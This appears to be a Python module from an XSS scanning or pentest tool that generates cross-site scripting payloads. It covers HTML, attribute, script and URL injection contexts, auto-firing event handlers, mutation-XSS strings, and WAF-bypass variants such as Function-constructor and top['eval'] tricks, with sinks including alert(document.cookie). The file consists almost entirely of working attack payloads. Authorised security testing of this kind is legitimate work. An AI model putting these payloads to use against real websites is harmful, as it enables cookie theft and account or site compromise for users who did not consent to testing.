import random

TAGS = [
    "script", "img", "svg", "body", "iframe", "details", "input",
    "select", "textarea", "video", "audio", "marquee", "a",
    "animate", "animatetransform", "set", "object", "embed", "meta",
    "link", "style", "math", "form", "button", "option", "optgroup",
    "noscript", "noembed", "noframes", "base", "picture", "source",
    "area",
]

EVENTS = [
    "onload", "onerror", "onfocus", "onclick", "onmouseover",
    "onpointerover", "ontoggle", "onbegin", "onend",
    "onanimationend", "onauxclick", "onblur", "onchange",
    "oncontextmenu", "ondblclick", "ondrag", "ondragend",
    "ondragenter", "ondragleave", "ondragover", "ondragstart",
    "ondrop", "oninput", "oninvalid", "onkeydown", "onkeypress",
    "onkeyup", "onmousedown", "onmousemove", "onmouseout",
    "onmouseup", "onpause", "onplay", "onplaying",
    "onpointercancel", "onpointerdown", "onpointerenter",
    "onpointerleave", "onpointermove", "onpointerout",
    "onpointerup", "onreset", "onscroll", "onsearch",
    "onseeked", "onseeking", "onselect", "onsubmit",
    "ontouchcancel", "ontouchend", "ontouchmove", "ontouchstart",
    "onvolumechange", "onwaiting", "onwheel",
    "onpointerover", "onpointerenter",
    "onbeforematch", "onbeforeprint", "onbeforeunload",
    "oncanplay", "oncanplaythrough",
    "oncontentvisibilityautostatechange",
    "oncuechange", "ondurationchange",
    "onhashchange", "onloadeddata", "onloadedmetadata",
    "onloadstart", "onmessage", "onpageshow", "onpopstate",
    "onprogress", "onrepeat", "onresize", "onstorage",
    "ontransitioncancel", "ontransitionend",
    "ontransitionrun", "ontransitionstart",
    "onunhandledrejection", "onbeforetoggle",
    "onscrollend", "onbeforeinput", "onvalidationstatuschange",
]

AUTO_FIRE_EVENTS = [
    "onload", "onerror", "onfocus", "onbegin", "onend",
    "onanimationend", "ontoggle", "onplay", "onplaying",
    "onbeforematch", "oncanplay", "oncanplaythrough",
    "oncontentvisibilityautostatechange",
    "oncuechange", "ondurationchange",
    "onhashchange", "onloadeddata", "onloadedmetadata",
    "onloadstart", "onmessage", "onpageshow", "onpopstate",
    "onprogress", "onrepeat", "onresize", "onstorage",
    "ontransitioncancel", "ontransitionend",
    "ontransitionrun", "ontransitionstart",
    "onunhandledrejection",
    "onscrollend", "onvalidationstatuschange",
    "onbeforeprint", "onbeforeunload",
]

INTERACTION_EVENTS = [
    "onclick", "onmouseover", "onmouseout", "onmouseup",
    "onpointerover", "onpointerout", "onpointerup",
    "onpointerenter", "onpointerleave", "onpointermove",
    "onmousedown", "onauxclick", "ondblclick",
    "ondrag", "ondragend", "ondragenter", "ondragleave",
    "ondragover", "ondragstart", "ondrop",
    "onkeydown", "onkeypress", "onkeyup",
    "oncontextmenu", "onchange", "onblur", "oninput",
    "onscroll", "onsearch", "onseeked", "onselecting",
    "onsubmit", "onreset", "onwheel",
    "onbeforetoggle", "onbeforeinput",
]

FUNCTIONS = [
    "prompt(5000/200)",
    "alert(6000/3000)",
    "alert(document.domain)",
    "prompt(document.domain)",
    "alert(document.cookie)",
    "prompt(document.cookie)",
    "print()",
    "fetch('//127.0.0.1/xss')",
    "setTimeout('alert(1)')",
    "eval('alert(1)')",
]

PATTERNS = [
    # ── HTML body injection ──
    ("<{tag}>{js}</{tag}>", ["script"]),
    ("<{tag}>{js}</{tag}>", ["xss"]),
    ("<img src=x {event}={js}>", ["img"]),
    ("<body {event}={js}>", ["body"]),
    ("<input {event}={js} autofocus>", ["input"]),
    ("<select {event}={js} autofocus>", ["select"]),
    ("<textarea {event}={js} autofocus>", ["textarea"]),
    ("<button {event}={js} autofocus>", ["button"]),
    ("<svg {event}={js}>", ["svg"]),
    ("<svg><{tag} {event}={js}>", ["animate", "animatetransform", "set"]),
    ("<details {event}={js} open>", ["details"]),
    ("<iframe srcdoc=\"<{tag}>{js}</{tag}>\">", ["script"]),
    ("<iframe {event}={js}>", ["iframe"]),
    ("<video src=x {event}={js}>", ["video"]),
    ("<audio src=x {event}={js}>", ["audio"]),
    ("<meta http-equiv=refresh content=\"0; url=javascript:{js}\">", ["meta"]),
    ("<{tag} {event}={js}>", ["object", "embed"]),
    ("<{tag} {event}={js}>", ["style"]),
    ("<a href=javascript:{js}>link</a>", ["a"]),
    ("<area href=javascript:{js}>", ["area"]),
    ("<form action=javascript:{js}><input type=submit>", ["form"]),
    ("<button formaction=javascript:{js}>click</button>", ["button"]),
    ("<svg><animate onbegin={js} attributeName=x dur=1s>", ["animate"]),
    ("<svg><animatetransform onbegin={js} attributeName=transform dur=1s>", ["animatetransform"]),
    ("<svg><set onbegin={js} attributeName=x to=1>", ["set"]),
    ("<svg><animate onend={js} attributeName=x dur=1s>", ["animate"]),
    ("<svg><animate onrepeat={js} attributeName=x dur=1s>", ["animate"]),
    ("<{tag} {event}=top[\"setTimeout\"](name)>", ["img", "svg", "body", "input", "details"]),
    ("<{tag} {event}=Function('{js}')()>", ["img", "svg", "body"]),
    ("<{tag} {event}=[].constructor.constructor('{js}')()>", ["img", "svg", "body"]),
    ("<{tag} {event}=Function`{js}`()>", ["img", "svg", "body"]),
    ("<{tag} {event}=setTimeout('{js}')>", ["img", "svg", "body"]),
    ("<{tag} {event}=eval('{js}')>", ["img", "svg", "body"]),
    ("<base href={js}>", ["base"]),
    # ── Script context breakouts ──
    ("';{js}//", ["xss", "script"]),
    ('";{js}//', ["xss", "script"]),
    ("</script><{tag} {event}={js}>", ["img", "svg", "body", "input", "details", "script"]),
    ("</script>{js}", ["xss"]),
    # ── Attribute context breakouts ──
    ('" {event}={js}>', ["img", "input", "body", "details", "select", "button", "a", "area"]),
    ("' {event}={js}>", ["img", "input", "body", "details", "select", "button", "a", "area"]),
    ('" {event}={js} autofocus>', ["input", "select", "textarea", "button"]),
    ("' {event}={js} autofocus>", ["input", "select", "textarea", "button"]),
    # ── URL / javascript: context ──
    ("javascript:{js}//", ["a", "area"]),
    ("javascript:{js}", ["a", "area"]),
    # ── Event handler value injection ──
    ("{js}//", ["xss"]),
]

MXSS_PAYLOADS = [
    '<noscript><p title="</noscript><img src=x onerror=alert(1)>">',
    '<svg><style><img src=x onerror=alert(1)></style></svg>',
    '<noembed><img title="</noembed><img src=x onerror=alert(1)>">',
    '<style><img src=x onerror=alert(1)></style>',
    '<form><math><mtext></form><form><mglyph><svg><mtext><textarea><a title="</textarea><img src=x onerror=alert(1)>">',
]

WAF_BYPASS_INDIRECT = [
    '<{tag} {event}=top["setTimeout"]("alert(1)")>',
    '<{tag} {event}=top["eval"]("alert(1)")>',
    '<{tag} {event}=Function`alert(1)`()>',
]


def is_autofire_event(event):
    return event in AUTO_FIRE_EVENTS


def choose_payload_func():
    return random.choice(FUNCTIONS)


def get_mxss_payloads(count=3):
    payloads = random.sample(MXSS_PAYLOADS, min(count, len(MXSS_PAYLOADS)))
    result = []
    for p in payloads:
        result.append({
            "payload": p,
            "tag": "mxss",
            "event": None,
            "js": "alert(1)",
            "autofire": True,
            "pattern": "mxss",
        })
    return result


def get_indirect_payloads(count=3):
    result = []
    for _ in range(count):
        pattern = random.choice(WAF_BYPASS_INDIRECT)
        tag = random.choice(["img", "svg", "body", "input", "details"])
        event = random.choice(["onload", "onerror", "onfocus"])
        payload = pattern.format(tag=tag, event=event)
        result.append({
            "payload": payload,
            "tag": tag,
            "event": event,
            "js": "indirect",
            "autofire": True,
            "pattern": pattern,
        })
    return result


def generate_payloads(count=10, waf_mode=False, context=None):
    payloads = []
    used = set()

    mxss_count = max(1, count // 5)
    mxss_payloads = get_mxss_payloads(mxss_count)
    for p in mxss_payloads:
        if p["payload"] not in used:
            used.add(p["payload"])
            payloads.append(p)

    indirect_count = max(1, count // 5)
    indirect_payloads = get_indirect_payloads(indirect_count)
    for p in indirect_payloads:
        if p["payload"] not in used:
            used.add(p["payload"])
            payloads.append(p)

    for _ in range(count * 3):
        if len(payloads) >= count:
            break

        pattern, valid_tags = random.choice(PATTERNS)
        tag = random.choice(valid_tags)
        js = choose_payload_func()

        if "{event}" in pattern:
            event_pool = INTERACTION_EVENTS if waf_mode else AUTO_FIRE_EVENTS
            event = random.choice(event_pool)
        else:
            event = None

        fmt_args = {"js": js}
        if "{tag}" in pattern:
            fmt_args["tag"] = tag
        if "{event}" in pattern:
            fmt_args["event"] = event
        try:
            payload = pattern.format(**fmt_args)
        except (KeyError, ValueError):
            continue

        if payload not in used:
            used.add(payload)
            payloads.append({
                "payload": payload,
                "tag": tag,
                "event": event,
                "js": js,
                "autofire": is_autofire_event(event) if event else True,
                "pattern": pattern,
            })

    return payloads


def generate_payloads_for_context(context, count=5, waf_mode=False):
    if context == "html_body":
        tags = ["script", "img", "body", "svg", "details", "video", "audio", "input"]
    elif context == "attribute":
        tags = ["img", "input", "body", "details", "select", "button", "a", "area"]
    elif context == "script_js":
        tags = ["script", "xss"]
    elif context == "url":
        tags = ["a", "area"]
    else:
        tags = ["script", "img", "body", "svg", "details", "input", "button", "select", "textarea", "video", "audio"]

    payloads = []
    used = set()
    event_pool = INTERACTION_EVENTS if waf_mode else AUTO_FIRE_EVENTS

    mxss_payloads = get_mxss_payloads(1)
    for p in mxss_payloads:
        if p["payload"] not in used:
            used.add(p["payload"])
            payloads.append(p)

    for pattern, valid_tags in PATTERNS:
        if len(payloads) >= count:
            break
        for tag in valid_tags:
            if len(payloads) >= count:
                break
            if tag not in tags:
                continue
            if context == "script_js" and tag == "script" and "<" in pattern:
                continue
            if context == "script_js" and tag == "xss" and "<" in pattern:
                continue
            if context == "attribute" and "<" in pattern:
                continue
            if context == "url" and "<" in pattern:
                continue
            if len(payloads) >= count:
                break
            js = choose_payload_func()
            event = random.choice(event_pool) if "{event}" in pattern else None
            fmt_args = {"js": js}
            if "{tag}" in pattern:
                fmt_args["tag"] = tag
            if "{event}" in pattern:
                fmt_args["event"] = event
            try:
                payload = pattern.format(**fmt_args)
            except (KeyError, ValueError):
                continue
            if payload not in used:
                used.add(payload)
                payloads.append({
                    "payload": payload, "tag": tag,
                    "event": event, "js": js,
                    "autofire": is_autofire_event(event) if event else True,
                    "pattern": pattern,
                })

    return payloads


def generate_single(waf_mode=False):
    if random.random() < 0.3:
        mxss = get_mxss_payloads(1)
        if mxss:
            return mxss[0]
        indirect = get_indirect_payloads(1)
        if indirect:
            return indirect[0]

    pattern, valid_tags = random.choice(PATTERNS)
    tag = random.choice(valid_tags)
    js = choose_payload_func()

    if "{event}" in pattern:
        event_pool = INTERACTION_EVENTS if waf_mode else AUTO_FIRE_EVENTS
        event = random.choice(event_pool)
    else:
        event = None

    fmt_args = {"js": js}
    if "{tag}" in pattern:
        fmt_args["tag"] = tag
    if "{event}" in pattern:
        fmt_args["event"] = event
    try:
        payload = pattern.format(**fmt_args)
    except (KeyError, ValueError):
        payload = pattern

    return {
        "payload": payload,
        "tag": tag,
        "event": event,
        "js": js,
        "autofire": is_autofire_event(event) if event else True,
        "pattern": pattern,
    }
